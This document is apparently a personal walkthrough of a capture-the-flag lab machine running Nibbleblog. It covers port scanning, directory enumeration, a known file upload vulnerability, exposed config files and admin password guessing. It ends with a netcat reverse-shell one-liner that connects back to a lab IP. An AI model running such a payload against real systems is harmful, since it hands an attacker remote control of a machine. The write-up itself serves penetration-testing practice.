
## **Enumeration**

We start by enumerating the opened port and the service versions for each of this port

```shell
# Scanning for opened tcp ports [initial scan]

sudo nmap -sV --open -oA nmap-initial-scan 10.10.10.75

```

![[Pasted image 20250729125849.png]]

From our scan, port 80, 22, --tcp ports-- are opened in the above screenshot

```shell
# Doing a full port tcp scan

sudo nmap -p- --open -oA nmap_full_tcp_scan 10.10.10.75
```

Checking the port 80, we see an interesting comment specifying a directory

![[Pasted image 20250729125949.png]]


Since we already know the ports that are opened, we can perform a script scan using nmap.

```shell
nmap -sC -p22,80,21 -oA nibble_script_scan 10.10.10.245
```
![[Pasted image 20250729115626.png]]

We do not get enough  information from the above scan. We end the nmap enumeration by using the http-enum script (Enumerates directories used by popular web applications and servers.)

## Web Foot-Printing 

We can use whatweb do identify the web application in use
![[Pasted image 20250729145357.png]]

A quick search on Google leads us to this website which contains information about the Nibbleblog File Upload vulnerability https://www.rapid7.com/db/modules/exploit/multi/http/nibbleblog_file_upload/

![[Pasted image 20250729150148.png]]


```sh
gobuster dir -u 10.10.10.75 --wordlist ~/Seclists/Discovery/Web-Content/common.txt
```

![[Pasted image 20250729150327.png]]

gobuster shows the admin.php exists and also includes a  README file which we can use to check for version information.

![[Pasted image 20250729151107.png]]

Up to this point, we have the following information
- A nibbleblog install potentially vulnerable to an authenticated file upload vulnerability
- Directory listing which confirmed that admin is a valid username
- Login brute-forcing protection blacklists our IP address after too many invalid login attempts.

Taking another look through the exposed directories, we find a config.xml at /nibbleblog/content/private/config.xml

```shell-session
curl -s http://10.129.42.190/nibbleblog/content/private/config.xml | xmllint --format -s
```

We DO SEE TWO MENTIONS OF NIBBLES IN THE SITE TITLE AS WELL AS THE NOTIFICATION e-mail address. This is also the name of the box. Could this be the admin password?

When performing password cracking offline with a tool such as hashcat, it is important to consider all of the information in front of us. [CeWL](https://github.com/digininja/CeWL) tool can be used to generate a wordlist by crawling websites.


Some of the import tools used to complete this machine
- LinEnum.sh
- payload
```shell-session
'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.2 8443 >/tmp/f'
```

